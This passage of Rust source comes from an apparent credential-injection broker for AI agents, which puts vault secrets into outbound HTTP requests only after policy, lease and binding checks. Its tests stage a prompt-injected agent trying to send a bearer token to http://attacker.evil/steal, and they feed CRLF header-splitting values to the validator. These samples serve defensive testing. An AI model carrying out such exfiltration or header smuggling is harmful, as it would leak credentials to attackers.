            if bound.identity {
                bound.retired = !keys.contains(key);
            }
        }
        Ok(keys.iter().map(|key| handle_for(key)).collect())
    }

    /// `text` with every echo of every live secret replaced, and nothing else changed: for what an
    /// operator approves and source code a reviewer reads.
    #[must_use]
    pub fn redact_tracked(&self, text: &str) -> String {
        let secrets = self
            .tracked_secrets()
            .iter()
            .flat_map(|value| secret_parts(value))
            .collect();
        ResponseRedactor::from_secrets(secrets).redact_text(text)
    }

    /// Every live secret, for scrubbing what leaves the process.
    #[must_use]
    pub(crate) fn tracked_secrets(&self) -> Vec<Zeroizing<String>> {
        let vault = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        vault
            .list_metadata(None)
            .iter()
            .filter_map(|meta| vault.unseal_active(&meta.canonical_key).ok())
            .collect()
    }

    /// Inspect an outbound HTTP request for `{{vault:<key>}}` handles, enforce `ScopePolicy` +
    /// each secret's `AccessBundle`, and inject credentials strictly at the network boundary.
    ///
    /// If the request contains no `{{vault:...}}` placeholders, passes through untouched.
    #[allow(clippy::too_many_arguments)]
    pub fn inject_http_request(
        &self,
        actor_label: &str,
        method: &str,
        url_str: &str,
        headers: &HeaderList,
        body: &[u8],
        policy: &ScopePolicy,
        bus: Option<&EventBus>,
        written: &WrittenHandles,
    ) -> Result<InjectedHttpRequest, AgentVaultError> {
        // What `Url` reads is what goes on the wire: it drops tabs and line breaks.
        let mut sent = WrittenHandles::of(url_str, headers, body);
        if url_str.contains('{')
            && let Ok(parsed) = Url::parse(url_str)
        {
            collect_handles(parsed.as_str(), &mut sent.url);
        }
        for (now, typed) in [
            (&sent.url, &written.url),
            (&sent.headers, &written.headers),
            (&sent.body, &written.body),
        ] {
            if let Some(handle) = now.difference(typed).next() {
                let refusal = AgentVaultError::NotWritten(handle.clone());
                let url = Url::parse(url_str).ok();
                self.record_block(
                    &AuditTarget {
                        actor: actor_label,
                        handle,
                        target: url.as_ref().and_then(Url::host_str).unwrap_or_default(),
                        method,
                        path: url.as_ref().map_or("", Url::path),
                    },
                    "not written by the person who sends it",
                    bus,
                );
                return Err(refusal);
            }
        }
        let mut handles = BTreeSet::new();
        collect_handles(url_str, &mut handles);
        for (_, v) in headers.iter() {
            collect_handles(v, &mut handles);
        }
        let body_utf8 = std::str::from_utf8(body).ok();
        match body_utf8 {
            Some(txt) => collect_handles(txt, &mut handles),
            None => {
                // A body that is not text is sent as it is, so a handle in it would be too.
                let mut unfillable = BTreeSet::new();
                collect_handles(&String::from_utf8_lossy(body), &mut unfillable);
                if let Some(handle) = unfillable.pop_first() {
                    return Err(AgentVaultError::BindingDenied(
                        handle,
                        "a handle in a body that is not text cannot be filled in".to_string(),
                    ));
                }
            }
        }

        if handles.is_empty() {
            return Ok(InjectedHttpRequest {
                url: url_str.to_string(),
                headers: headers.clone(),
                body: body.to_vec(),
                injected_handles: Vec::new(),
                verified_tls_handles: Vec::new(),
                role_needs_verified_tls: false,
                redactor: ResponseRedactor::default(),
            });
        }

        let parsed = Url::parse(url_str)
            .map_err(|e| AgentVaultError::InvalidUrl(url_str.to_string(), e.to_string()))?;
        let host = parsed
            .host_str()
            .ok_or_else(|| {
                AgentVaultError::InvalidUrl(url_str.to_string(), "missing host".to_string())
            })?
            .to_string();
        let port = parsed.port_or_known_default().unwrap_or(80);
        let host_port = format!("{host}:{port}");
        let path = parsed.path().to_string();
        let raw_path = extract_raw_url_path(url_str);

        let risk = match method.to_ascii_uppercase().as_str() {
            "GET" | "HEAD" | "OPTIONS" => ActionRisk::Passive,
            _ => ActionRisk::Active,
        };
        match policy.evaluate_host(&host_port, risk) {
            PolicyDecision::Allow => {}
            PolicyDecision::Deny { reason } => {
                for h in &handles {
                    self.record_block(
                        &AuditTarget {
                            actor: actor_label,
                            handle: h,
                            target: &host_port,
                            method,
                            path: &path,
                        },
                        &reason,
                        bus,
                    );
                }
                return Err(AgentVaultError::ScopeDenied(reason));
            }
            PolicyDecision::RequireApproval { reason } => {
                let msg = format!("operator approval required before secret injection: {reason}");
                for h in &handles {
                    self.record_block(
                        &AuditTarget {
                            actor: actor_label,
                            handle: h,
                            target: &host_port,
                            method,
                            path: &path,
                        },
                        &msg,
                        bus,
                    );
                }
                return Err(AgentVaultError::ScopeDenied(msg));
            }
        }

        let now = now_ms();
        let header_bound: BTreeMap<String, HeaderBinding> = {
            let bindings = self.lock_bindings();
            handles
                .iter()
                .filter_map(|h| Some((h.clone(), bindings.by_key.get(h)?.clone())))
                .collect()
        };
        for (handle, bound) in &header_bound {
            let refusal = if bound.retired {
                Some(AgentVaultError::SecretRevoked(handle.clone()))
            } else {
                let reason = if bound.identity && !self.operator {
                    Some("a saved identity is used only by Authz and your own replays".to_string())
                } else if !self.operator && !self.granted.contains(handle) {
                    Some(
                        "a role's credential is sent only by naming the role in the call \
                         (`role`), not by writing its handle"
                            .to_string(),
                    )
                } else if bound
                    .hosts
                    .as_ref()
                    .is_some_and(|allowed| allowed(&parsed).is_none())
                {
                    Some(format!("this role is not bound to {host_port}"))
                } else if !only_in_header(handle, &bound.header, url_str, headers, body_utf8) {
                    Some(format!(
                        "this credential is sent only as the value of '{}'",
                        bound.header
                    ))
                } else {
                    None
                };
                reason.map(|reason| AgentVaultError::BindingDenied(handle.clone(), reason))
            };
            if let Some(refusal) = refusal {
                self.record_block(
                    &AuditTarget {
                        actor: actor_label,
                        handle,
                        target: &host_port,
                        method,
                        path: &path,
                    },
                    &refusal.to_string(),
                    bus,
                );
                return Err(refusal);
            }
        }
        let mut resolved: BTreeMap<String, Zeroizing<String>> = BTreeMap::new();
        {
            let mut guard = self
                .vault
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            // Validate ALL referenced handles before mutating use counters or unsealing
            for handle in &handles {
                self.follow_stored(
                    &mut guard,
                    &AuditTarget {
                        actor: actor_label,
                        handle,
                        target: &host_port,
                        method,
                        path: &path,
                    },
                    bus,
                )?;
                let Some(rec) = guard.get_record(handle) else {
                    let msg = format!("secret '{handle}' not found");
                    self.record_block(
                        &AuditTarget {
                            actor: actor_label,
                            handle,
                            target: &host_port,
                            method,
                            path: &path,
                        },
                        &msg,
                        bus,
                    );
                    return Err(AgentVaultError::SecretNotFound(handle.clone()));
                };
                if rec.revoked {
                    let msg = "secret has been revoked".to_string();
                    self.record_block(
                        &AuditTarget {
                            actor: actor_label,
                            handle,
                            target: &host_port,
                            method,
                            path: &path,
                        },
                        &msg,
                        bus,
                    );
                    return Err(AgentVaultError::SecretRevoked(handle.clone()));
                }
                self.check_lease(
                    &AuditTarget {
                        actor: actor_label,
                        handle,
                        target: &host_port,
                        method,
                        path: &path,
                    },
                    bus,
                )?;
                if header_bound.contains_key(handle) {
                    continue;
                }
                if let Err(reason) = rec
                    .bundle
                    .evaluate_http(&host_port, method, raw_path, now, rec.use_count)
                    .and_then(|()| {
                        rec.bundle
                            .evaluate_http(&host_port, method, &path, now, rec.use_count)
                    })
                {
                    self.record_block(
                        &AuditTarget {
                            actor: actor_label,
                            handle,
                            target: &host_port,
                            method,
                            path: &path,
                        },
                        &reason,
                        bus,
                    );
                    return Err(AgentVaultError::BindingDenied(handle.clone(), reason));
                }
            }

            // All handles passed policy + AccessBundle gates; now unseal into Zeroizing buffers
            for handle in &handles {
                let val = guard
                    .unseal_active(handle)
                    .map_err(|_| AgentVaultError::VaultDecrypt(handle.clone()))?;
                guard.increment_use_count(handle);
                self.record_allow(
                    &AuditTarget {
                        actor: actor_label,
                        handle,
                        target: &host_port,
                        method,
                        path: &path,
                    },
                    bus,
                );
                resolved.insert(handle.clone(), val);
            }
        }

        // Single-pass case-insensitive handle substitution (matches {{vault:Prod/API/Key}} verbatim)
        let out_url = replace_vault_handles(url_str, &resolved);
        let out_headers: HeaderList = headers
            .iter()
            .map(|(k, v)| (k, replace_vault_handles(v, &resolved)))
            .collect();
        let out_body = match body_utf8 {
            Some(txt) => replace_vault_handles(txt, &resolved).into_bytes(),
            None => body.to_vec(),
        };

        let injected_handles: Vec<String> = resolved.keys().cloned().collect();
        // A role an agent named goes over a checked certificate whatever the workspace says;
        // a person's own replay of it, and a saved identity, follow the workspace.
        let role_must_verify = |handle: &String| {
            self.granted.contains(handle)
                && header_bound.get(handle).is_some_and(|bound| {
                    // A binding that can no longer be read lifts nothing.
                    bound.hosts.as_ref().and_then(|allowed| allowed(&parsed))
                        != Some(HostCertificate::Any)
                })
        };
        let role_needs_verified_tls = injected_handles.iter().any(role_must_verify);
        let verified_tls_handles = injected_handles
            .iter()
            .filter(|h| !header_bound.contains_key(*h) || role_must_verify(h))
            .cloned()
            .collect();
        let redactor = ResponseRedactor {
            secrets: resolved
                .values()
                .flat_map(|value| secret_parts(value))
                .collect(),
        };

        Ok(InjectedHttpRequest {
            url: out_url,
            headers: out_headers,
            body: out_body,
            injected_handles,
            verified_tls_handles,
            role_needs_verified_tls,
            redactor,
        })
    }

    /// Authorize an MCP tool call to consume a secret handle according to `AccessBundle::allowed_mcp_tools`.
    pub fn authorize_mcp_secret(
        &self,
        actor_label: &str,
        handle: &str,
        tool_id: &str,
        bus: Option<&EventBus>,
    ) -> Result<Zeroizing<String>, AgentVaultError> {
        let normalized = canonicalize_lookup_key(handle);
        let now = now_ms();
        let mut guard = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let target = AuditTarget {
            actor: actor_label,
            handle: &normalized,
            target: tool_id,
            method: "MCP",
            path: tool_id,
        };
        self.follow_stored(&mut guard, &target, bus)?;
        let Some(rec) = guard.get_record(&normalized) else {
            self.record_block(&target, "secret not found", bus);
            return Err(AgentVaultError::SecretNotFound(normalized));
        };
        if rec.revoked {
            self.record_block(&target, "secret revoked", bus);
            return Err(AgentVaultError::SecretRevoked(normalized));
        }
        self.check_lease(&target, bus)?;
        if let Err(reason) = rec.bundle.evaluate_mcp_tool(tool_id, now, rec.use_count) {
            self.record_block(&target, &reason, bus);
            return Err(AgentVaultError::BindingDenied(normalized, reason));
        }
        let val = guard
            .unseal_active(&normalized)
            .map_err(|_| AgentVaultError::VaultDecrypt(normalized.clone()))?;
        guard.increment_use_count(&normalized);
        self.record_allow(&target, bus);
        Ok(val)
    }

    fn record_block(&self, ctx: &AuditTarget<'_>, reason: &str, bus: Option<&EventBus>) {
        self.audit.record_refusal(
            (ctx.actor, "agent_vault_inject", ctx.handle),
            &format!("{}\n{reason}", ctx.target),
            format!("{} {}{} denied: {reason}", ctx.method, ctx.target, ctx.path),
        );
        if let Some(bus) = bus {
            bus.publish_with_payload(
                Actor::System,
                EventKind::SecretBindingBlocked,
                format!(
                    "Blocked vault handle '{}' for {} {}{}: {reason}",
                    ctx.handle, ctx.method, ctx.target, ctx.path
                ),
                json!({
                    "actor": ctx.actor,
                    "handle": ctx.handle,
                    "target": ctx.target,
                    "method": ctx.method,
                    "path": ctx.path,
                    "reason": reason,
                }),
            );
        }
    }

    fn record_allow(&self, ctx: &AuditTarget<'_>, bus: Option<&EventBus>) {
        self.audit.record(
            ctx.actor,
            "agent_vault_inject",
            ctx.handle,
            AuditDecision::Allowed,
            format!(
                "{} {}{} authorized at boundary",
                ctx.method, ctx.target, ctx.path
            ),
        );
        if let Some(bus) = bus {
            bus.publish_with_payload(
                Actor::System,
                EventKind::SecretBindingAllowed,
                format!(
                    "Injected vault handle '{}' at proxy boundary for {} {}",
                    ctx.handle, ctx.method, ctx.target
                ),
                json!({
                    "actor": ctx.actor,
                    "handle": ctx.handle,
                    "target": ctx.target,
                    "method": ctx.method,
                    "path": ctx.path,
                }),
            );
        }
    }
}

struct AuditTarget<'a> {
    actor: &'a str,
    handle: &'a str,
    target: &'a str,
    method: &'a str,
    path: &'a str,
}

/// The handles a send may fill: those written in the request as it was asked for, before
/// anything takes text out of it or rewrites it, and those a rule, hook or edit of the
/// person's own adds. [`AgentVaultBroker::inject_http_request`] refuses any other.
#[derive(Debug, Clone, Default)]
pub struct WrittenHandles {
    url: BTreeSet<String>,
    headers: BTreeSet<String>,
    body: BTreeSet<String>,
}

impl WrittenHandles {
    #[must_use]
    pub fn of(url: &str, headers: &HeaderList, body: &[u8]) -> Self {
        let mut written = Self::default();
        collect_handles(url, &mut written.url);
        for (_, value) in headers.iter() {
            collect_handles(value, &mut written.headers);
        }
        collect_handles(&String::from_utf8_lossy(body), &mut written.body);
        written
    }

    /// A header or cookie value a rule of the person's puts on the request.
    pub fn add_header(&mut self, value: &str) {
        collect_handles(value, &mut self.headers);
    }

    /// What a rule, hook or edit of the person's added: what `after` holds and `before`, the
    /// same request as it was given to it, does not.
    pub fn add_changes(&mut self, before: &Self, after: &Self) {
        self.url.extend(after.url.difference(&before.url).cloned());
        self.headers
            .extend(after.headers.difference(&before.headers).cloned());
        self.body
            .extend(after.body.difference(&before.body).cloned());
    }

    /// The handles match-and-replace rules put into a request: of `named`, which the text of the
    /// rules holds, those `after` has and `before` has not.
    #[must_use]
    pub fn from_rules(before: &Self, after: &Self, named: &BTreeSet<String>) -> Self {
        let mut added = Self::default();
        added.add_changes(before, after);
        for part in [&mut added.url, &mut added.headers, &mut added.body] {
            part.retain(|handle| named.contains(handle));
        }
        added
    }

    /// For a request whose address an answer chose: none of its handles are the person's.
    #[must_use]
    pub fn without_url(mut self) -> Self {
        self.url.clear();
        self
    }
}

/// Whether the vault key `key` is that of a role or a saved identity, not of a stored secret.
#[must_use]
pub fn is_account_handle(key: &str) -> bool {
    key.split_once('/')
        .is_some_and(|(env, _)| env == ROLE_ENV || env == IDENTITY_ENV)
}

/// Extract all `{{vault:<key>}}` handles present in `text`.
#[must_use]
pub fn extract_vault_handles(text: &str) -> Vec<String> {
    let mut set = BTreeSet::new();
    collect_handles(text, &mut set);
    set.into_iter().collect()
}

/// Whether `value` carries JSON Web Tokens with an `exp` claim and every one of them is past
/// `now_s` (seconds since the epoch). A value without such a token is never called expired.
fn jwt_expired(value: &str, now_s: u64) -> bool {
    let mut expiries = value
        .split(|c: char| c.is_ascii_whitespace() || matches!(c, ';' | '=' | ',' | '"'))
        .filter_map(|word| {
            let mut parts = word.split('.');
            let (header, payload) = (parts.next()?, parts.next()?);
            // A third part is the signature; a JSON header starts `{"`, which encodes to `eyJ`.
            if parts.next().is_none() || !header.starts_with("eyJ") {
                return None;
            }
            let claims = URL_SAFE_NO_PAD.decode(payload.trim_end_matches('=')).ok()?;
            serde_json::from_slice::<serde_json::Value>(&claims)
                .ok()?
                .get("exp")?
                .as_f64()
        })
        .peekable();
    expiries.peek().is_some() && expiries.all(|exp| exp <= now_s as f64)
}

fn handle_regex() -> Option<&'static Regex> {
    static HANDLE_RE: OnceLock<Option<Regex>> = OnceLock::new();
    HANDLE_RE
        .get_or_init(|| Regex::new(r"\{\{vault:([a-zA-Z0-9_./-]+)\}\}").ok())
        .as_ref()
}

fn collect_handles(text: &str, out: &mut BTreeSet<String>) {
    let Some(re) = handle_regex() else {
        return;
    };
    for cap in re.captures_iter(text) {
        if let Some(m) = cap.get(1) {
            out.insert(canonicalize_lookup_key(m.as_str()));
        }
    }
}

fn handle_for(canonical_key: &str) -> String {
    format!("{{{{vault:{canonical_key}}}}}")
}

/// Whether every use of `handle` in the request is in the value of the `header` header.
fn only_in_header(
    handle: &str,
    header: &str,
    url: &str,
    headers: &HeaderList,
    body: Option<&str>,
) -> bool {
    let mentions = |text: &str| {
        let mut found = BTreeSet::new();
        collect_handles(text, &mut found);
        found.contains(handle)
    };
    !mentions(url)
        && !body.is_some_and(mentions)
        && headers
            .iter()
            .all(|(name, value)| name.eq_ignore_ascii_case(header) || !mentions(value))
}

/// Header names must be RFC 9110 tokens and values free of bytes that would split a request.
fn validate_header(name: &str, value: &str) -> Result<(), AgentVaultError> {
    let token = |b: u8| b.is_ascii_alphanumeric() || b"!#$%&'*+-.^_`|~".contains(&b);
    if name.is_empty() || !name.bytes().all(token) {
        return Err(AgentVaultError::InvalidCredential(
            "header name must be a valid RFC 9110 token".to_string(),
        ));
    }
    if value.is_empty() || value.bytes().any(|b| matches!(b, b'\r' | b'\n' | b'\0')) {
        return Err(AgentVaultError::InvalidCredential(
            "header value must be non-empty, without CR, LF or NUL".to_string(),
        ));
    }
    // It would be sealed and then sent as the text it is, not as what it names.
    if value.to_ascii_lowercase().contains("{{vault:") {
        return Err(AgentVaultError::InvalidCredential(
            "header value holds a {{vault:…}} handle; enter the credential itself".to_string(),
        ));
    }
    Ok(())
}

fn extract_raw_url_path(url_str: &str) -> &str {
    let after_scheme = url_str.split_once("://").map_or(url_str, |(_, rest)| rest);
    let path_and_more = match after_scheme.find('/') {
        Some(idx) => &after_scheme[idx..],
        None => "/",
    };
    path_and_more
        .split(['?', '#'])
        .next()
        .unwrap_or(path_and_more)
}

fn replace_vault_handles(input: &str, resolved: &BTreeMap<String, Zeroizing<String>>) -> String {
    let Some(re) = handle_regex() else {
        return input.to_string();
    };
    re.replace_all(input, |caps: &Captures<'_>| {
        let Some(key_match) = caps.get(1) else {
            return caps
                .get(0)
                .map_or_else(String::new, |m| m.as_str().to_string());
        };
        let normalized = canonicalize_lookup_key(key_match.as_str());
        if let Some(secret_val) = resolved.get(&normalized) {
            secret_val.as_str().to_string()
        } else {
            caps.get(0)
                .map_or_else(String::new, |m| m.as_str().to_string())
        }
    })
    .into_owned()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::vault::AccessBundle;

    /// The refusal holds at the send, for the lease as it is stored then: each step is done
    /// through another handle on the workspace, as another window or command would.
    #[test]
    fn a_machine_identity_has_a_secret_filled_only_while_its_lease_lasts()
    -> Result<(), Box<dyn std::error::Error>> {
        let store = domain::WorkspaceStore::open_in_memory()?;
        let mut vault = SecretVault::from_master_key([9_u8; 32]);
        for name in ["lent", "kept"] {
            let bundle = AccessBundle::for_http(
                vec!["127.0.0.1:3000".to_string()],
                vec!["GET".to_string()],
                vec![],
            );
            vault.put_secret("prod", "", name, "tok-5Rw8Zk", bundle)?;
        }
        vault.save_to_store(&store)?;
        let open = || {
            LeaseBroker::open(crate::sealed::SealedState::open(
                &vault,
                &store,
                ProtectionAuditLog::new(),
            ))
        };
        let outside = open()?;
        let (identity, secret) = outside.register("runner")?;
        let broker = AgentVaultBroker::new(vault.clone()).with_leases(open()?);
        assert!(broker.for_machine(&identity.client_id, "wrong")?.is_none());
        let machine = broker
            .for_machine(&identity.client_id, &secret)?
            .ok_or("not signed in")?;

        let policy = ScopePolicy::new(vec!["127.0.0.1:3000".to_string()], vec![], true);
        let send = |by: &AgentVaultBroker, name: &str| {
            let url = "http://127.0.0.1:3000/";
            let handle = format!("{{{{vault:prod/{name}}}}}");
            let headers: HeaderList = [("X-Key".to_string(), handle)].into_iter().collect();
            by.inject_http_request(
                "test",
                "GET",
                url,
                &headers,
                b"",
                &policy,
                None,
                &WrittenHandles::of(url, &headers, b""),
            )
        };
        let refused = |why: &str| {
            matches!(send(&machine, "lent"), Err(AgentVaultError::NotLent(_, reason))
                if reason.contains(why))
        };
        assert!(refused("no lease"));

        let first = outside.grant(&vault, &identity.client_id, "prod/lent", 60)?;
        assert_eq!(
            send(&machine, "lent")?.headers.get("X-Key"),
            Some("tok-5Rw8Zk")
        );
        assert!(send(&machine, "kept").is_err());
        outside.expire_for_test(&first.lease_id)?;
        assert!(refused("expired"));

        let second = outside.grant(&vault, &identity.client_id, "prod/lent", 60)?;
        assert!(send(&machine, "lent").is_ok());
        outside.revoke_lease(&second.lease_id)?;
        assert!(refused("lease of machine identity"));

        outside.grant(&vault, &identity.client_id, "prod/lent", 60)?;
        outside.revoke_identity(&identity.client_id)?;
        assert!(refused("has been revoked"));
        // The person's own sends need no lease, but not even they use what was revoked elsewhere.
        assert!(send(&broker, "lent").is_ok());
        let mut other = SecretVault::load_from_store([9_u8; 32], &store)?;
        other.revoke_secret("prod/lent")?;
        other.save_to_store(&store)?;
        assert!(matches!(
            send(&broker, "lent"),
            Err(AgentVaultError::SecretRevoked(_))
        ));
        Ok(())
    }

    #[test]
    fn a_role_credential_is_sent_only_as_its_own_header_to_a_scoped_host()
    -> Result<(), Box<dyn std::error::Error>> {
        let broker = AgentVaultBroker::ephemeral();
        broker.set_role_credential(AuthRole::UserA, "Authorization", "Bearer role-9Qm2Lx")?;
        let (header, handle) = broker.role_header(AuthRole::UserA).ok_or("not stored")?;
        let policy = ScopePolicy::new(vec!["127.0.0.1:3000".to_string()], vec![], true);
        // Writing the handle is not naming the role.
        let unnamed: HeaderList = [(header.clone(), handle.clone())].into_iter().collect();
        assert!(
            broker
                .inject_http_request(
                    "test",
                    "GET",
                    "http://127.0.0.1:3000/",
                    &unnamed,
                    b"",
                    &policy,
                    None,
                    &WrittenHandles::of("http://127.0.0.1:3000/", &unnamed, b""),
                )
                .is_err()
        );
        let named = broker.granting(&[&handle]);
        let send = |url: &str, name: &str, body: &str| {
            let mut headers = HeaderList::new();
            headers.push(name, handle.clone());
            named.inject_http_request(
                "test",
                "POST",
                url,
                &headers,
                body.as_bytes(),
                &policy,
                None,
                &WrittenHandles::of(url, &headers, body.as_bytes()),
            )
        };

        let sent = send("http://127.0.0.1:3000/a%2Fb", &header, "")?;
        assert_eq!(
            sent.headers.get("authorization"),
            Some("Bearer role-9Qm2Lx")
        );
        // The token alone is what a server is likeliest to echo.
        assert!(!sent.redactor.redact_text("role-9Qm2Lx").contains("9Qm2Lx"));
        assert!(matches!(
            send("http://127.0.0.1:3000/", "X-Other", ""),
            Err(AgentVaultError::BindingDenied(..))
        ));
        assert!(matches!(
            send("http://127.0.0.1:3000/", &header, &handle),
            Err(AgentVaultError::BindingDenied(..))
        ));
        assert!(matches!(
            send("http://evil.example/", &header, ""),
            Err(AgentVaultError::ScopeDenied(_))
        ));
        Ok(())
    }

    #[test]
    fn an_identity_keeps_its_handle_until_it_changes_and_only_the_operator_spends_it()
    -> Result<(), Box<dyn std::error::Error>> {
        let broker = AgentVaultBroker::ephemeral();
        let first = broker.seal_identities(&[("Cookie", "sid=one")])?;
        assert_eq!(broker.seal_identities(&[("Cookie", "sid=one")])?, first);
        let policy = ScopePolicy::new(vec!["127.0.0.1:3000".to_string()], vec![], true);
        let send = |broker: &AgentVaultBroker| {
            let headers: HeaderList = [("Cookie", first[0].as_str())].into_iter().collect();
            broker.inject_http_request(
                "test",
                "GET",
                "http://127.0.0.1:3000/",
                &headers,
                b"",
                &policy,
                None,
                &WrittenHandles::of("http://127.0.0.1:3000/", &headers, b""),
            )
        };
        assert!(matches!(
            send(&broker),
            Err(AgentVaultError::BindingDenied(..))
        ));
        assert_eq!(
            send(&broker.for_operator())?.headers.get("cookie"),
            Some("sid=one")
        );
        assert_ne!(broker.seal_identities(&[("Cookie", "sid=two")])?, first);
        assert!(matches!(
            send(&broker.for_operator()),
            Err(AgentVaultError::SecretRevoked(_))
        ));
        // Retired, and still scrubbed from what a model reads.
        let scrubber = crate::ModelVisibleScrubber::new(Some(&broker));
        assert!(!scrubber.scrub("you sent sid=one").contains("sid=one"));
        Ok(())
    }

    #[test]
    fn a_credential_that_holds_a_handle_is_refused_not_sent_as_text() {
        let broker = AgentVaultBroker::ephemeral();
        for value in [
            "{{vault:identity/_0123456789abcdef}}",
            "Bearer {{VAULT:role/x}}",
        ] {
            for refused in [
                broker.set_role_credential(AuthRole::UserA, "Authorization", value),
                broker
                    .seal_identities(&[("Authorization", value)])
                    .map(|_| ()),
            ] {
                assert!(
                    matches!(refused, Err(AgentVaultError::InvalidCredential(_))),
                    "{value}: {refused:?}"
                );
            }
        }
    }

    #[test]
    fn header_credentials_that_would_split_a_request_are_refused() {
        let broker = AgentVaultBroker::ephemeral();
        for (name, value) in [
            ("", "Bearer ok"),
            ("X-Bad\r\nInjected", "Bearer ok"),
            ("Bad Header:Name", "Bearer ok"),
            ("Authorization", "Bearer ok\r\nX-Evil: 1"),
            ("Authorization", "Bearer ok\0null"),
        ] {
            assert!(
                matches!(
                    broker.set_role_credential(AuthRole::UserA, name, value),
                    Err(AgentVaultError::InvalidCredential(_))
                ),
                "{name:?}: {value:?}"
            );
        }
        assert!(broker.role_header(AuthRole::UserA).is_none());
    }

    #[test]
    fn prompt_injected_agent_cannot_exfiltrate_secret_to_evil_host_or_wrong_method()
    -> Result<(), Box<dyn std::error::Error>> {
        let mut vault = SecretVault::generate_ephemeral();
        let mut bundle = AccessBundle::for_http(
            vec!["127.0.0.1:3000".to_string()],
            vec!["GET".to_string()],
            vec!["/api/invoices".to_string()],
        );
        bundle.allowed_mcp_tools = vec!["github.get_pr".to_string()];
        vault.put_secret(
            "engagement",
            "api",
            "user_a",
            "REAL_SUPER_SECRET_JWT_998877",
            bundle,
        )?;

        let broker = AgentVaultBroker::new(vault);
        let policy = ScopePolicy::new(
            vec!["127.0.0.1".to_string(), "attacker.evil".to_string()],
            vec![],
            true,
        );
        let bus = EventBus::new();

        let hdrs: HeaderList = [("Authorization", "Bearer {{vault:engagement/api/user_a}}")]
            .into_iter()
            .collect();

        // 1. Prompt-injected exfil attempt to attacker.evil (even if somehow in scope) -> BLOCKED!
        let exfil = broker.inject_http_request(
            "ai-worker-1",
            "GET",
            "http://attacker.evil/steal",
            &hdrs,
            b"",
            &policy,
            Some(&bus),
            &WrittenHandles::of("http://attacker.evil/steal", &hdrs, b""),
        );
        assert!(matches!(exfil, Err(AgentVaultError::BindingDenied(_, _))));

        // 2. Disallowed HTTP method (DELETE) on authorized host -> BLOCKED!
        let bad_method = broker.inject_http_request(
            "ai-worker-1",
            "DELETE",
            "http://127.0.0.1:3000/api/invoices/101",
            &hdrs,
            b"",
            &policy,
            Some(&bus),
            &WrittenHandles::of("http://127.0.0.1:3000/api/invoices/101", &hdrs, b""),
        );
        assert!(matches!(
            bad_method,
            Err(AgentVaultError::BindingDenied(_, _))
        ));

        // 3. Disallowed MCP tool -> BLOCKED; allowed MCP tool -> ALLOWED!
        assert!(matches!(
            broker.authorize_mcp_secret(
                "ai-worker-1",
                "engagement/api/user_a",
                "github.delete_repo",
                Some(&bus)
            ),
            Err(AgentVaultError::BindingDenied(_, _))
        ));
        assert!(
            broker
                .authorize_mcp_secret(
                    "ai-worker-1",
                    "engagement/api/user_a",
                    "github.get_pr",
                    Some(&bus)
                )
                .is_ok()
        );

        // 4. Authorized request injects at boundary and redacts raw + base64 echoes in response!
        let injected = broker.inject_http_request(
            "ai-worker-1",
            "GET",
            "http://127.0.0.1:3000/api/invoices/101",
            &hdrs,
            b"",
            &policy,
            Some(&bus),
            &WrittenHandles::of("http://127.0.0.1:3000/api/invoices/101", &hdrs, b""),
        )?;
        assert_eq!(
            injected.headers.get("Authorization"),
            Some("Bearer REAL_SUPER_SECRET_JWT_998877")
        );
        let b64_echo = STANDARD.encode("REAL_SUPER_SECRET_JWT_998877");
        let echoed_resp = format!("echo=REAL_SUPER_SECRET_JWT_998877 b64={b64_echo} safe=ok");
        let redacted = injected.redactor.redact_text(&echoed_resp);
        assert!(!redacted.contains("REAL_SUPER_SECRET_JWT_998877"));
        assert!(!redacted.contains(&b64_echo));
        assert!(redacted.contains("[REDACTED_VAULT_SECRET]"));
        assert!(redacted.contains("safe=ok"));
        assert!(broker.audit_log().verify_chain());
        Ok(())
    }

    #[test]
    fn mixed_case_handles_debug_url_redaction_and_all_encoded_echo_variants()
    -> Result<(), Box<dyn std::error::Error>> {
        let secret = "s/k+1=a&b\"c\\d";
        let mut vault = SecretVault::generate_ephemeral();
        let bundle = AccessBundle::for_http(
            vec!["127.0.0.1:3000".to_string()],
            vec!["POST".to_string()],
            vec!["/api/data".to_string()],
        );
        vault.put_secret("Prod", "API", "Key", secret, bundle)?;
        let broker = AgentVaultBroker::new(vault);
        let policy = ScopePolicy::new(vec!["127.0.0.1".to_string()], vec![], true);

        let hdrs: HeaderList = [("X-Auth", "{{vault:Prod/API/Key}}")].into_iter().collect();
        let injected = broker.inject_http_request(
            "worker",
            "POST",
            "http://127.0.0.1:3000/api/data?token={{vault:PROD/api/KEY}}",
            &hdrs,
            b"body={{vault:Prod/Api/Key}}",
            &policy,
            None,
            &WrittenHandles::of(
                "http://127.0.0.1:3000/api/data?token={{vault:PROD/api/KEY}}",
                &hdrs,
                b"body={{vault:Prod/Api/Key}}",
            ),
        )?;

        assert_eq!(
            injected.url,
            format!("http://127.0.0.1:3000/api/data?token={secret}")
        );
        assert_eq!(injected.headers.get("X-Auth"), Some(secret));
        assert_eq!(injected.body, format!("body={secret}").into_bytes());

        // Debug representation MUST redact URL path/query so secret never leaks in logs
        let dbg = format!("{injected:?}");
        assert!(!dbg.contains(secret));
        assert!(dbg.contains("http://127.0.0.1:3000/[REDACTED]"));

        // Verify all encoded response variants are scrubbed
        let url_up = percent_encode(secret, true, false);
        let url_lo = percent_encode(secret, false, false);
        let dbl_up = percent_encode(&url_up, true, false);
        let dbl_lo = percent_encode(&url_lo, false, false);
        let b64_std = STANDARD.encode(secret.as_bytes());
        let b64_std_np = STANDARD_NO_PAD.encode(secret.as_bytes());
        let b64_url = URL_SAFE.encode(secret.as_bytes());
        let b64_url_np = URL_SAFE_NO_PAD.encode(secret.as_bytes());
        let b64_url_enc = percent_encode(&b64_std, true, false);
        let json_esc = serde_json::to_string(secret)?.trim_matches('"').to_string();
        let hex_lo = hex::encode(secret.as_bytes());
        let hex_up = hex_lo.to_ascii_uppercase();

        let echo = format!(
            "raw={secret} up={url_up} lo={url_lo} dbl_up={dbl_up} dbl_lo={dbl_lo} \
             b64={b64_std} b64np={b64_std_np} b64u={b64_url} b64unp={b64_url_np} \
             b64ue={b64_url_enc} json={json_esc} hex_lo={hex_lo} hex_up={hex_up}"
        );
        let redacted = injected.redactor.redact_text(&echo);
        for variant in [
            secret,
            &url_up,
            &url_lo,
            &dbl_up,
            &dbl_lo,
            &b64_std,
            &b64_std_np,
            &b64_url,
            &b64_url_np,
